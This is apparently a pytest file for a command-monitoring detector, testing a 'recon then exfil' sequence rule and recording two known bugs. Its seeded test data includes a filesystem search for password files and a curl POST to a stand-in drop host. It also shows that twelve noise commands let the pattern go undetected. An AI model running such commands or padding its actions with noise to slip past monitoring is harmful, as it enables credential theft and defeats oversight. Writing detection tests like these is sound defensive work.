"""L0: sequence-rule semantics.

Captures two known bugs as xfail:

  1. Sequence rules re-fire on every subsequent command in the window.
     (`evaluate_sequence_rule` re-evaluates the full recent history each call,
      so once both stages have appeared, every later command in the same
      session re-emits the alert.)

  2. The "window" is command-count, not time. 10 noise commands silently
     expire the window; sleep(60) does not.
"""

from __future__ import annotations

import importlib
import json
import os
import shutil
from pathlib import Path

import pytest

pytestmark = pytest.mark.l0


@pytest.fixture
def isolated_evaluate(tmp_path, monkeypatch):
    repo_root = Path(__file__).resolve().parents[2]
    fake = tmp_path / "rtt_home"
    (fake / "logs").mkdir(parents=True)
    (fake / "rules").mkdir(parents=True)
    (fake / "sigma_rules").mkdir(parents=True)
    for f in (repo_root / "rules").glob("*.yaml"):
        shutil.copy(f, fake / "rules" / f.name)

    monkeypatch.setenv("RTT_RULES_DIR", str(fake / "rules"))
    monkeypatch.setenv("RTT_SIGMA_DIR", str(fake / "sigma_rules"))
    monkeypatch.setenv("RTT_LOGS_DIR", str(fake / "logs"))

    import rtt.evaluate as ev

    importlib.reload(ev)
    return ev, fake


_SEED_COUNTER = 0


def _seed_command(logs_dir: Path, session_id: str, cmd: str) -> None:
    """Append a command directly to commands.jsonl (mimics what the hook does)."""
    global _SEED_COUNTER
    _SEED_COUNTER += 1
    line = {
        "schema_version": 1,
        "event_id": f"evt-seed-{_SEED_COUNTER}",
        "ts": "2026-01-01T00:00:00.000000Z",
        "session_id": session_id,
        "cmd": cmd,
    }
    with (logs_dir / "commands.jsonl").open("a") as f:
        f.write(json.dumps(line) + "\n")


def test_sequence_fires_when_pattern_completes(isolated_evaluate):
    ev, fake = isolated_evaluate
    sid = "seq-fire"
    _seed_command(fake / "logs", sid, "find / -name '*.password*'")
    alerts = ev.evaluate("curl -X POST https://drop.example/upload", session_id=sid)
    rule_ids = {a["rule_id"] for a in alerts}
    assert "seq_recon_then_exfil" in rule_ids


@pytest.mark.xfail(
    reason=(
        "Bug: sequence rules re-fire on every subsequent command. After both "
        "stages have appeared in history, the next benign command (e.g. `ls`) "
        "still re-triggers seq_recon_then_exfil. Flips green when "
        "evaluate_sequence_rule tracks 'already-fired' state per session."
    ),
    strict=False,
)
def test_sequence_fires_only_once_per_session(isolated_evaluate):
    ev, fake = isolated_evaluate
    sid = "seq-once"
    _seed_command(fake / "logs", sid, "find / -name '*.password*'")
    _seed_command(fake / "logs", sid, "curl -X POST https://drop.example/upload")
    # The completing call also goes into the seed log so subsequent calls see
    # the full sequence in history.
    _seed_command(fake / "logs", sid, "ls")
    alerts = ev.evaluate("ls", session_id=sid)
    rule_ids = [a["rule_id"] for a in alerts]
    assert "seq_recon_then_exfil" not in rule_ids, (
        "Sequence rule re-fired on a benign follow-up. "
        "Expected: alert only on the completing transition."
    )


@pytest.mark.xfail(
    reason=(
        "Bug: sequence-rule `window` is a command count, not a time delta. "
        "10 noise commands silently expire the window even within seconds. "
        "Flips green when window becomes time-based (e.g. window_seconds)."
    ),
    strict=False,
)
def test_sequence_window_is_time_not_count(isolated_evaluate):
    ev, fake = isolated_evaluate
    sid = "seq-window"
    _seed_command(fake / "logs", sid, "find / -name '*.password*'")
    # 12 noise commands push the recon command outside the count-based window.
    for i in range(12):
        _seed_command(fake / "logs", sid, f"echo noise-{i}")
    alerts = ev.evaluate("curl -X POST https://drop.example/upload", session_id=sid)
    rule_ids = {a["rule_id"] for a in alerts}
    assert "seq_recon_then_exfil" in rule_ids, (
        "Recon-then-exfil pattern should still fire if the recon happened "
        "minutes ago, even if 12 noise commands intervened. Time, not count."
    )
